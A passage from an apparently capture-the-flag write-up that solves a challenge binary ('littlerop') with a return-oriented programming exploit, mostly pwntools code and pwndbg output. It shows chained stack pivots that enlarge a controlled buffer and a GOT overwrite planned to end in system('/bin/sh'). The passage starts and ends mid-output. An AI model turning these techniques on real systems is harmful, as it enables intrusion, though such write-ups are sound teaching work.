        chain = chain + cyclic(0x20 - len(chain))

        r.send(chain + p64(rbp) + p64(rip))

    if True:
        # Fourth read: read in data to `newer_buffer`, and... do something with the stack
        rbp = 0x41424344
        rip = 0x45464748
        r.send(cyclic(0x20, alphabet=string.ascii_uppercase).encode() + p64(rbp) + p64(rip))
```

If we execute this, we'll be able to write to `0x404900` correctly:

```
pwndbg>

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x708814d147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404900 ◂— 'AAAABAAACAAADAAAEAAAFAAAGAAAHAAADCBA'
 R8   0x708814e1bf10 (initial+16) ◂— 4
 R9   0x708814fdc040 ◂— endbr64
 R10  0x708814c065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffe9c7b2938 —▸ 0x7ffe9c7b4ac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x708815010040 (_rtld_global) —▸ 0x7088150112e0 ◂— 0
*RBP  0x41424344
*RSP  0x404928 ◂— 0x45464748 /* 'HGFE' */
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404900 ◂— 0
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
   0x4011ba <vuln+29>    call   read@plt                    <read@plt>

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
 ► 0x4011c1 <vuln+36>    ret                                <0x45464748>
    ↓



────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404928 ◂— 0x45464748 /* 'HGFE' */
01:0008│     0x404930 ◂— 0
... ↓        6 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1       0x45464748 None
   2              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/48bx 0x404900
0x404900:       0x41    0x41    0x41    0x41    0x42    0x41    0x41    0x41
0x404908:       0x43    0x41    0x41    0x41    0x44    0x41    0x41    0x41
0x404910:       0x45    0x41    0x41    0x41    0x46    0x41    0x41    0x41
0x404918:       0x47    0x41    0x41    0x41    0x48    0x41    0x41    0x41
0x404920:       0x44    0x43    0x42    0x41    0x00    0x00    0x00    0x00
0x404928:       0x48    0x47    0x46    0x45    0x00    0x00    0x00    0x00
```

Additionally, we have arbitrary `rbp` and `rsp` control! The most straightforward idea here is to just continue chaining `read` calls:

```
    payload = cyclic(0x40, alphabet=string.ascii_uppercase).encode()

    if True:
        # Fourth read: read in data to `newer_buffer`, and set up for another read call to `newer_buffer + 0x20`
        rbp = newer_buffer + 0x40
        rip = vuln + 12
        r.send(payload[0:0x20] + p64(rbp) + p64(rip))

    if True:
        # Fifth read: read in data to `newer_buffer + 0x20`
        rbp = 0x41424344
        rip = 0x45464748
        r.send(payload[0x20:0x40] + p64(rbp) + p64(rip))
```

However, this doesn't quite work:

```
pwndbg>
0x00000000004011ba in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x404920 —▸ 0x404940 ◂— 0
 RBX  0
 RCX  0x7576d45147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404920 —▸ 0x404940 ◂— 0
 R8   0x7576d461bf10 (initial+16) ◂— 4
 R9   0x7576d470d040 ◂— endbr64
 R10  0x7576d44065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffd6d24eba8 —▸ 0x7ffd6d24fac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7576d4741040 (_rtld_global) —▸ 0x7576d47422e0 ◂— 0
 RBP  0x404940 ◂— 0
 RSP  0x404930 ◂— 0
*RIP  0x4011ba (vuln+29) ◂— call read@plt
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
b+ 0x4011c1 <vuln+36>    ret

   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]     RAX => 0x404920 —▸ 0x404940 ◂— 0
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404920 —▸ 0x404940 ◂— 0
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
 ► 0x4011ba <vuln+29>    call   read@plt                    <read@plt>
        fd: 0 (pipe:[263433095])
        buf: 0x404920 —▸ 0x404940 ◂— 0
        nbytes: 0x30

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret

   0x4011c2 <main>       endbr64
   0x4011c6 <main+4>     push   rbp
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404930 ◂— 0
01:0008│-008 0x404938 ◂— 0
02:0010│ rbp 0x404940 ◂— 0
... ↓        5 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011ba vuln+29
   1              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> ni

Program received signal SIGSEGV, Segmentation fault.
Download failed: Invalid argument.  Continuing without source file ./io/../sysdeps/unix/sysv/linux/read.c.
0x00007576d45147ea in __GI___libc_read (fd=0, buf=0x404920, nbytes=48) at ../sysdeps/unix/sysv/linux/read.c:27
warning: 27     ../sysdeps/unix/sysv/linux/read.c: No such file or directory
Download failed: Invalid argument.  Continuing without source file ./io/../sysdeps/unix/sysv/linux/read.c.
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
*RAX  0x30
 RBX  0
 RCX  0x7576d45147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404920 ◂— 'IAAAJAAAKAAALAAAMAAANAAAOAAAPAAADCBA'
 R8   0x7576d461bf10 (initial+16) ◂— 4
 R9   0x7576d470d040 ◂— endbr64
 R10  0x7576d44065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffd6d24eba8 —▸ 0x7ffd6d24fac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7576d4741040 (_rtld_global) —▸ 0x7576d47422e0 ◂— 0
 RBP  0x404940 ◂— 0x41424344 /* 'DCBA' */
*RSP  0x404928 ◂— 'KAAALAAAMAAANAAAOAAAPAAADCBA'
*RIP  0x7576d45147ea (read+26) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
 ► 0x7576d45147ea <read+26>    ret                                <0x4141414c4141414b>
    ↓









────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404928 ◂— 'KAAALAAAMAAANAAAOAAAPAAADCBA'
01:0008│-010 0x404930 ◂— 'MAAANAAAOAAAPAAADCBA'
02:0010│-008 0x404938 ◂— 'OAAAPAAADCBA'
03:0018│ rbp 0x404940 ◂— 0x41424344 /* 'DCBA' */
04:0020│+008 0x404948 ◂— 0x45464748 /* 'HGFE' */
05:0028│+010 0x404950 ◂— 0
... ↓        2 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0   0x7576d45147ea read+26
   1 0x4141414c4141414b None
   2 0x4141414e4141414d None
   3 0x414141504141414f None
   4       0x41424344 None
   5       0x45464748 None
   6              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/64bx 0x404900
0x404900:       0x41    0x41    0x41    0x41    0x42    0x41    0x41    0x41
0x404908:       0x43    0x41    0x41    0x41    0x44    0x41    0x41    0x41
0x404910:       0x45    0x41    0x41    0x41    0x46    0x41    0x41    0x41
0x404918:       0x47    0x41    0x41    0x41    0x48    0x41    0x41    0x41
0x404920:       0x49    0x41    0x41    0x41    0x4a    0x41    0x41    0x41
0x404928:       0x4b    0x41    0x41    0x41    0x4c    0x41    0x41    0x41
0x404930:       0x4d    0x41    0x41    0x41    0x4e    0x41    0x41    0x41
0x404938:       0x4f    0x41    0x41    0x41    0x50    0x41    0x41    0x41
```

While we do successfully write the data into the buffer, we now segfault as our stack pointer is now pointing back into the buffer data. This isn't very helpful, since this means we'd have to break up our buffer with this data, ruining the point of the attack. But why didn't this happen before?

If we look at the first read into `0x404900` and note the stack position, we note that our stack position is actually at `0x404810`, as shown below. In our second read into `0x404920`,
our stack has moved down to `0x404930`, meaning that it will try to read the return address from `0x404928`, as we see in the crash.

```
pwndbg>
0x00000000004011ba in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x404900 ◂— 0
 RBX  0
 RCX  0x72acd33147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404900 ◂— 0
 R8   0x72acd341bf10 (initial+16) ◂— 4
 R9   0x72acd3530040 ◂— endbr64
 R10  0x72acd32065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffff8b0d8a8 —▸ 0x7ffff8b0fac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x72acd3564040 (_rtld_global) —▸ 0x72acd35652e0 ◂— 0
 RBP  0x404920 ◂— 0
 RSP  0x404810 ◂— 'aaaabaaacaaadaaa'
*RIP  0x4011ba (vuln+29) ◂— call read@plt
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
b+ 0x4011c1 <vuln+36>    ret

   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]     RAX => 0x404900 ◂— 0
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404900 ◂— 0
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
 ► 0x4011ba <vuln+29>    call   read@plt                    <read@plt>
        fd: 0 (pipe:[263438340])
        buf: 0x404900 ◂— 0
        nbytes: 0x30

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret

   0x4011c2 <main>       endbr64
   0x4011c6 <main+4>     push   rbp
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404810 ◂— 'aaaabaaacaaadaaa'
01:0008│-108 0x404818 ◂— 'caaadaaa'
02:0010│-100 0x404820 —▸ 0x404800 —▸ 0x404920 ◂— 0
03:0018│-0f8 0x404828 —▸ 0x4011c0 (vuln+35) ◂— leave
04:0020│-0f0 0x404830 ◂— 0
... ↓        3 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011ba vuln+29
   1              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Thus, instead of directly going to `read`, we need to pivot the stack (again!) back to the original buffer. Since we've only used half of the old buffer, this means we can get two
0x20 byte writes for each one 0x20 byte write! Let's set this up:

```python
    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer    # return to [1] below
        rip = pivot

        # Third read: set `rbp-0x20` to `newer_buffer` and re-enter read ([1])
        chain = p64(newer_buffer + 0x20) + p64(vuln + 12)
        #             set `rbp-0x20` to `newer_buffer+0x20` and re-enter read ([2])
        chain += p64(newer_buffer + 0x40) + p64(vuln + 12)

        # chain will be placed at new_buffer

        r.send(chain + p64(rbp) + p64(rip))

    payload = cyclic(0x40, alphabet=string.ascii_uppercase).encode()

    if True:
        # Fourth read: read in data to `newer_buffer`, and pivot the stack to return control to [2]
        rbp = new_buffer + 0x10
        rip = pivot
        r.send(payload[0:0x20] + p64(rbp) + p64(rip))

    if True:
        # Fifth read: read in data to `newer_buffer + 0x20`
        rbp = 0x41424344
        rip = 0x45464748
        r.send(payload[0x20:0x40] + p64(rbp) + p64(rip))
```

If we step through this in the debugger, we can see the second pivot succeed:

```
pwndbg>

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x77d5695147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404900 ◂— 0x4141414241414141 ('AAAABAAA')
 R8   0x77d56961bf10 (initial+16) ◂— 4
 R9   0x77d569686040 ◂— endbr64
 R10  0x77d5694065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffc562b3a78 —▸ 0x7ffc562b5ac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x77d5696ba040 (_rtld_global) —▸ 0x77d5696bb2e0 ◂— 0
*RBP  0x404940 ◂— 0
*RSP  0x404818 —▸ 0x4011a9 (vuln+12) ◂— lea rax, [rbp - 0x20]
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+12>
    ↓
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+12>
    ↓
   0x4011c0 <vuln+35>    leave
 ► 0x4011c1 <vuln+36>    ret                                <vuln+12>
    ↓
   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]     RAX => 0x404920 —▸ 0x404810 —▸ 0x404940 ◂— ...
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404920 —▸ 0x404810 —▸ 0x404940 ◂— ...
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
   0x4011ba <vuln+29>    call   read@plt                    <read@plt>
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404818 —▸ 0x4011a9 (vuln+12) ◂— lea rax, [rbp - 0x20]
01:0008│-120 0x404820 —▸ 0x404800 —▸ 0x404920 —▸ 0x404810 —▸ 0x404940 ◂— ...
02:0010│-118 0x404828 —▸ 0x4011c0 (vuln+35) ◂— leave
03:0018│-110 0x404830 ◂— 0
... ↓        4 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1         0x4011a9 vuln+12
   2              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/64bx 0x404900
0x404900:       0x41    0x41    0x41    0x41    0x42    0x41    0x41    0x41
0x404908:       0x43    0x41    0x41    0x41    0x44    0x41    0x41    0x41
0x404910:       0x45    0x41    0x41    0x41    0x46    0x41    0x41    0x41
0x404918:       0x47    0x41    0x41    0x41    0x48    0x41    0x41    0x41
0x404920:       0x10    0x48    0x40    0x00    0x00    0x00    0x00    0x00
0x404928:       0xc0    0x11    0x40    0x00    0x00    0x00    0x00    0x00
0x404930:       0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
0x404938:       0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
```

After our first read into `0x404900`, we've written all of the data in, and then pivoted `rsp` back to `0x404818`, which contains our second `vuln+12` address. `rbp` is now set to
`0x404940` (`newer_buffer + 0x40`), allowing us to write to `0x404920`. Stepping forward a bit shows us that we've been able to write both sections of our payload, and also continue
to have full control over `rbp` and `rip`!

```
pwndbg>

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x77d5695147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404920 ◂— 'IAAAJAAAKAAALAAAMAAANAAAOAAAPAAADCBA'
 R8   0x77d56961bf10 (initial+16) ◂— 4
 R9   0x77d569686040 ◂— endbr64
 R10  0x77d5694065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffc562b3a78 —▸ 0x7ffc562b5ac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x77d5696ba040 (_rtld_global) —▸ 0x77d5696bb2e0 ◂— 0
*RBP  0x41424344
*RSP  0x404948 ◂— 0x45464748 /* 'HGFE' */
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404920 —▸ 0x404810 —▸ 0x404940 ◂— ...
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
   0x4011ba <vuln+29>    call   read@plt                    <read@plt>

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
 ► 0x4011c1 <vuln+36>    ret                                <0x45464748>
    ↓



────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404948 ◂— 0x45464748 /* 'HGFE' */
01:0008│     0x404950 ◂— 0
... ↓        6 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1       0x45464748 None
   2              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/64bx 0x404900
0x404900:       0x41    0x41    0x41    0x41    0x42    0x41    0x41    0x41
0x404908:       0x43    0x41    0x41    0x41    0x44    0x41    0x41    0x41
0x404910:       0x45    0x41    0x41    0x41    0x46    0x41    0x41    0x41
0x404918:       0x47    0x41    0x41    0x41    0x48    0x41    0x41    0x41
0x404920:       0x49    0x41    0x41    0x41    0x4a    0x41    0x41    0x41
0x404928:       0x4b    0x41    0x41    0x41    0x4c    0x41    0x41    0x41
0x404930:       0x4d    0x41    0x41    0x41    0x4e    0x41    0x41    0x41
0x404938:       0x4f    0x41    0x41    0x41    0x50    0x41    0x41    0x41
```

## the killchain

At this point, we can repeat this technique as many times as we want to. Previously, we know our proposed attack method requires at least 9 gadgets. We've doubled our controlled
buffer from 4 to 8 gadgets, so let's double it again to 16. This is the exact same technique as before, but just repeated.

```python
exe_rop = ROP(exe)
libc_rop = ROP(libc)
vuln = exe.symbols['vuln']
pivot = exe_rop.leave.address

new_buffer = 0x404800
newer_buffer = 0x404900
newest_buffer = 0x404a00

def main():
    r = conn()

    if True:
        # First read: set `rbp-0x20` to `new_buffer` and re-enter read
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer    # return to [1] below
        rip = pivot

        # Third read: set `rbp-0x20` to `newer_buffer` and re-enter read ([1])
        chain = p64(newer_buffer + 0x20) + p64(vuln + 12)
        #             set `rbp-0x20` to `newer_buffer+0x20` and re-enter read ([2])
        chain += p64(newer_buffer + 0x40) + p64(vuln + 12)

        # chain will be placed at new_buffer

        r.send(chain + p64(rbp) + p64(rip))

    # payload will be placed at newer_buffer
    payload = p64(newest_buffer + 0x20) + p64(vuln + 12)    # [3] \
            + p64(newest_buffer + 0x40) + p64(vuln + 12) \
            + p64(newest_buffer + 0x60) + p64(vuln + 12) \
            + p64(newest_buffer + 0x80) + p64(vuln + 12)

    if True:
        # First read of intermediate 0x40 buffer: read in data to `newer_buffer`, and pivot the stack to return control to [2]
        rbp = new_buffer + 0x10
        rip = pivot
        r.send(payload[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of intermediate 0x40 buffer: read in data to `newer_buffer + 0x20`, and pivot the stack to return control to the chain in `payload`
        rbp = newer_buffer
        rip = pivot
        r.send(payload[0x20:0x40] + p64(rbp) + p64(rip))

    killchain = b''
    killchain = killchain + cyclic(0x80 - len(killchain))

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x10
        rip = pivot
        r.send(killchain[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of killchain: read in data to `newest_buffer + 0x20`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x20
        rip = pivot
        r.send(killchain[0x20:0x40] + p64(rbp) + p64(rip))
    if True:
        # Third read of killchain: read in data to `newest_buffer + 0x40`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x30
        rip = pivot
        r.send(killchain[0x40:0x60] + p64(rbp) + p64(rip))
    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = 0x41424344
        rip = 0x45464748
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))
```

Running this until we fault at `0x45464748` gives:

```
pwndbg>
0x0000000045464748 in ?? ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x7c77661147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404a60 ◂— 'yaaazaabbaabcaabdaabeaabfaabgaabDCBA'
 R8   0x7c776621bf10 (initial+16) ◂— 4
 R9   0x7c77663f4040 ◂— endbr64
 R10  0x7c77660065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fff3f1ffea8 —▸ 0x7fff3f200ac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7c7766428040 (_rtld_global) —▸ 0x7c77664292e0 ◂— 0
 RBP  0x41424344
*RSP  0x404a90 ◂— 0
*RIP  0x45464748
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
Invalid address 0x45464748










────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404a90 ◂— 0
... ↓        7 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0       0x45464748 None
   1              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/144bx 0x404a00
0x404a00:       0x61    0x61    0x61    0x61    0x62    0x61    0x61    0x61
0x404a08:       0x63    0x61    0x61    0x61    0x64    0x61    0x61    0x61
0x404a10:       0x65    0x61    0x61    0x61    0x66    0x61    0x61    0x61
0x404a18:       0x67    0x61    0x61    0x61    0x68    0x61    0x61    0x61
0x404a20:       0x69    0x61    0x61    0x61    0x6a    0x61    0x61    0x61
0x404a28:       0x6b    0x61    0x61    0x61    0x6c    0x61    0x61    0x61
0x404a30:       0x6d    0x61    0x61    0x61    0x6e    0x61    0x61    0x61
0x404a38:       0x6f    0x61    0x61    0x61    0x70    0x61    0x61    0x61
0x404a40:       0x71    0x61    0x61    0x61    0x72    0x61    0x61    0x61
0x404a48:       0x73    0x61    0x61    0x61    0x74    0x61    0x61    0x61
0x404a50:       0x75    0x61    0x61    0x61    0x76    0x61    0x61    0x61
0x404a58:       0x77    0x61    0x61    0x61    0x78    0x61    0x61    0x61
0x404a60:       0x79    0x61    0x61    0x61    0x7a    0x61    0x61    0x62
0x404a68:       0x62    0x61    0x61    0x62    0x63    0x61    0x61    0x62
0x404a70:       0x64    0x61    0x61    0x62    0x65    0x61    0x61    0x62
0x404a78:       0x66    0x61    0x61    0x62    0x67    0x61    0x61    0x62
0x404a80:       0x44    0x43    0x42    0x41    0x00    0x00    0x00    0x00
0x404a88:       0x48    0x47    0x46    0x45    0x00    0x00    0x00    0x00
```

Now, we have enough space for 16 gadgets!

Recall our goal:
1. Point `read` at the GOT entry for `setbuf` and overwrite the low byte with `0xaa`
2. Call `setbuf@plt`, which is now pointing at the `pop rbx ; pop rbp ; ret` gadget. Pop `rbx = &(pop rdi ; ret) - &read` and `rbp = &read@got.plt + 0x3d`
3. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `pop rdi`
4. Call `read@plt` (aka `pop rdi`). Pop `rdi = "/bin/sh\0"`
5. Call `setbuf@plt` again, and pop `rbx = &(system) - &(pop rdi ; ret)` and `rbp = &read@got.plt + 0x3d`
6. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `system`
7. Call `read@plt` (aka `system` now). Win!

Let's do this one step at a time: overwrite `setbuf`'s GOT entry. To do this, we'll again use `read`, and this time only send a single byte. Re-entering at `vuln+12` again is
the easiest solution, as we'll be able to point `rbp` at `setbuf + 0x20` and get our write.

We'll go ahead and define a few useful addresses:

```python
setbuf_plt = exe.plt['setbuf']
read_plt = exe.plt['setbuf']
setbuf_got = exe.got['setbuf']
read_got = exe.got['read']
```

Now, let's modify our payload to pivot back into `newest_buffer`, which allows us to set `rbp` and re-enter to `vuln+12`. We'll send the single byte `0xaa` at the end.

```python3
    killchain = b''

    killchain += p64(setbuf_got + 0x20) + p64(vuln + 12)

    killchain = killchain + cyclic(0x80 - len(killchain))

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        ...

    ...

    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = newest_buffer
        rip = pivot
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))

    # Low byte overwrite
    r.send(b'\xaa')
```

and run it...

```
pwndbg>

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  1
 RBX  0
 RCX  0x71d5d17147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x71d5d1687faa (rewind+138) ◂— pop rbx
 R8   0x71d5d181bf10 (initial+16) ◂— 4
 R9   0x71d5d18a6040 ◂— endbr64
 R10  0x71d5d16065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffec5669918 —▸ 0x7ffec566aac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x71d5d18da040 (_rtld_global) —▸ 0x71d5d18db2e0 ◂— 0
*RBP  0
*RSP  0x404040 (stdout@GLIBC_2.2.5) —▸ 0x71d5d181b780 (_IO_2_1_stdout_) ◂— 0xfbad2087
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011b2       <vuln+21>              mov    rsi, rax              RSI => 0x404018 (setbuf@got[plt]) —▸ 0x71d5d1687fe0 (setbuf) ◂— endbr64
   0x4011b5       <vuln+24>              mov    edi, 0                EDI => 0
   0x4011ba       <vuln+29>              call   read@plt                    <read@plt>

   0x4011bf       <vuln+34>              nop
   0x4011c0       <vuln+35>              leave
 ► 0x4011c1       <vuln+36>              ret                                <_IO_2_1_stdout_>
    ↓
   0x71d5d181b780 <_IO_2_1_stdout_>      xchg   dword ptr [rax], esp
   0x71d5d181b782 <_IO_2_1_stdout_+2>    lodsd  eax, dword ptr [rsi]
   0x71d5d181b783 <_IO_2_1_stdout_+3>    sti
   0x71d5d181b784 <_IO_2_1_stdout_+4>    add    byte ptr [rax], al
   0x71d5d181b786 <_IO_2_1_stdout_+6>    add    byte ptr [rax], al
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404040 (stdout@GLIBC_2.2.5) —▸ 0x71d5d181b780 (_IO_2_1_stdout_) ◂— 0xfbad2087
01:0008│     0x404048 ◂— 0
02:0010│     0x404050 (stdin@GLIBC_2.2.5) —▸ 0x71d5d181aaa0 (_IO_2_1_stdin_) ◂— 0xfbad208b
